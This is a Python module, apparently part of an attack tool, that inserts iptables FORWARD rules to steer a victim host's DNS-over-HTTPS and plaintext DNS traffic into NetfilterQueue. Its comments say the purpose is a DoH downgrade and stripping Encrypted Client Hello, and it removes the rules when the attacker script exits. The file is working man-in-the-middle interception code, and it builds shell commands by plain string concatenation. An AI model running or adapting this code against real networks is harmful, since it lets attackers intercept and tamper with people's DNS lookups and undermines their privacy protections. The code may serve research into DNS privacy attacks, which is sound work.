#Iptable Rules Generator Functions:

# General References: [DNSScapy] (note: we use subprocess instead of os.system as it is now deprecated)
# Quick Syntax & Values References: [iptablesCheatsheet]

#Import Libraries:
import subprocess
import random

# randomly set NFQUEUE number; used for linking the iptable rules to the NetfilterQueue callback that handles it
dohQueueNum=random.randint(1,10) #for DoH downgrade
dnsQueueNum=random.randint(1,10) #for the ECH stripping

while (dnsQueueNum==dohQueueNum): #avoid duplicate queue number
    dnsQueueNum=random.randint(1,10)

def forwardRuleAdd(ipTableRuleArgs): #we need to add FORWARD rules to redirected packets to NetfilterQuque (which we will later edit using scapy)
    ipTableRuleArgsLen=len(ipTableRuleArgs)

    forwardRule="iptables -I FORWARD" #to insert the rules at top of the rules default position (1)

    for i in range(ipTableRuleArgsLen):
        ruleArg=ipTableRuleArgs[i]
        forwardRule=forwardRule+" "+ruleArg #combine base rules + additional arguments

    subprocess.run(forwardRule,shell=True) #pass created rule to shell to add it to iptables (effectively enabling forwarding)

def iptableRulesDisplay(forwardRuleAddNum): #Display results cleanly
    print(">>> The following IPtable rules were sucessfully created:")
    print("----------------------------------------------------------------------------------------------------------------------------")
    command=f"iptables -L FORWARD -n -v --line-numbers | awk 'NR==2 || ($1 >= 1 && $1 <= {forwardRuleAddNum})'" 
    subprocess.run(command,shell=True)
    print("----------------------------------------------------------------------------------------------------------------------------")

def iptableRulesSet(DoHResolverIPs, attackMode, victimIP):
    if (attackMode=="1"): #if the D-N mode is selected, we don't need to intercept at all; in fact, we need traffic to flow normally without tampering
        return 0
    
    DoHResolverIPsLen=len(DoHResolverIPs)

    #For DoH:
    rulePos=1 #add rules at incremental positions in iptables (1,2,3,....)
    for i in range(DoHResolverIPsLen):#for each resolver IP (in the common list), build the args of the rule and pass it back to the forwardRuleAdd() to create its rule
        resolverIP=DoHResolverIPs[i]

        for TransProtocls in ("tcp","udp"):
            #the ips of the resolvers are known (ahead of time, since they are common) so we can limit the rule to it + pass it to its NetfilterQuque queue (for later drop)
            DoHRuleArgs=[str(rulePos),"-p",TransProtocls,"-s",victimIP,"-d",resolverIP,"--dport","443","-j","NFQUEUE","--queue-num",str(dohQueueNum)] #arguments for the rules; #we match DoH traffic and specify the target application as NFQUEUE 
                                                                                                                                #with its respective queue number (that was selected at random previously)
            forwardRuleAdd(DoHRuleArgs)
            rulePos+=1

    for TransProtocls in ("udp","tcp"):
        #For Plaintext DNS:
        #same thing as for DoH; but we use a different queue (which was also selected at random). Note that unlike DoH, its harder to limit dns resolver ips
        DNSoutRuleArgs=[str(rulePos),"-p",TransProtocls,"-s",victimIP,"--dport","53","-j","NFQUEUE","--queue-num",str(dnsQueueNum)] #for outbound traffic: from victim to dns resolver
        forwardRuleAdd(DNSoutRuleArgs)
        rulePos+=1

        DNSinRuleArgs=[str(rulePos),"-p",TransProtocls,"-d",victimIP,"--sport","53","-j","NFQUEUE","--queue-num",str(dnsQueueNum)]#for inbound traffic: from dns resolver to victim
        forwardRuleAdd(DNSinRuleArgs)
        rulePos+=1

    forwardRuleAddNum=rulePos-1#the position of the last rule is effectively the number of rules created; we will use this to delete these rules

    iptableRulesDisplay(forwardRuleAddNum)

    return forwardRuleAddNum


def iptableRulesDrop(forwardRuleAddNum): #after we exit the attacker script, we delete all rules cleanly (in reverse order, by using the their position as reference)

    for i in range(forwardRuleAddNum, 0, -1):
        forwardRuleDel="iptables -D FORWARD"+" "+str(i)
        subprocess.run(forwardRuleDel,shell=True)
    
    print(">>> All initially created IPtable rules were sucessfully deleted!")